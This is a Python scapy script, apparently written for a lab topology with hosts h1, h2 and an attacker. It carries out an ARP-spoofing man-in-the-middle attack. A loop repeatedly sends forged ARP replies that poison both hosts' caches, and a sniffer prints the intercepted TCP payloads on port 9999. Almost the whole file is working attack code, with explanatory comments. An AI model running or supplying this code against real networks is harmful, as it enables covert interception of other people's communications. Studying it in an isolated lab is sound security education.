from scapy.all import Ether, ARP, sendp, sniff, TCP, Raw
import threading
import time
import socket

# Save all MACs from the topology
# This is assuming the attacker knows the MAC addresses of the targets
h1_MAC = "96:b7:ff:09:ad:8b"
h2_MAC = "1e:6e:91:bd:29:c6"
attacker_MAC = "e2:cd:d7:26:d9:10"

# All IPs on the topology:
h1_IP = "10.0.0.2"
h2_IP = "10.0.0.3"
attacker_IP = "10.0.0.1"

"""
Function that sends a forged ARP reply to a target.
target_IP (str): the IP we send the forged ARP reply to,
target_MAC (str): who we send the packet,
spoofed_IP (str): the IP of the system we want to spoof
"""
def ARP_spoof():
	"""
	explanation of ARP command (mostly for myself because I keep forgetting):
	op: the ARP operand type,
	pdst: protocol destination, aka. the target's IP
	hwdst: hardware destination, aka. the MAC address of the target,
	psrc: the IP the attacker is claiming to be,
	hwsrc: the MAC address you're claiming the IP belongs to, apparently it is 
	not necessary to include, but I still do.
	"""
	while True:
		packet1 = Ether(dst=h1_MAC) / ARP(op="is-at", pdst=h1_IP, hwdst=h1_MAC, psrc=h2_IP, hwsrc=attacker_MAC) # tell h1 that I am h2
		packet2 = Ether(dst=h2_MAC) / ARP(op="is-at", pdst=h2_IP, hwdst=h2_MAC, psrc=h1_IP, hwsrc=attacker_MAC) # tell h2 that I am h1
		
		# you need to wrap the ARP inside an Ether layer, because we need to send the packet 
		# in layer 2. Removing Ether and using "send" instead of "sendp" means we send it at
		# layer 3, which creates ambiguity for where the packet should end up, and we get a warning
		# I am writing this for my own sanity, so I realize why I did this later. 
		sendp(packet1, verbose=False)
		sendp(packet2, verbose=False)
		time.sleep(2)
	
# Now, we need to actually sniff for the packets, to read the information we're not supposed to see:
def listen_loop():
	port = 9999
	s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	s.bind(("", port))
	s.listen(1)
	print(f"listening on port {port}, CTRL+C to stop")
	while True:
		conn, IP_addr = s.accept()
		print(f"connection from {IP_addr}")
		data = conn.recv(1024)
		print(f"Received message: {data.decode()}")
		conn.close()

def process_packet(pkt):
	if pkt.haslayer(TCP) and pkt.haslayer(Raw):
		payload = pkt[Raw].load
		print(f"Intercepted message: {payload.decode(errors='ignore')}")

# start a thread for ARP spoofing, and start listening:
spoof_thread = threading.Thread(target=ARP_spoof, daemon=True)
spoof_thread.start()
sniff(iface="attacker-eth0", filter="tcp port 9999", prn=process_packet, store=False)
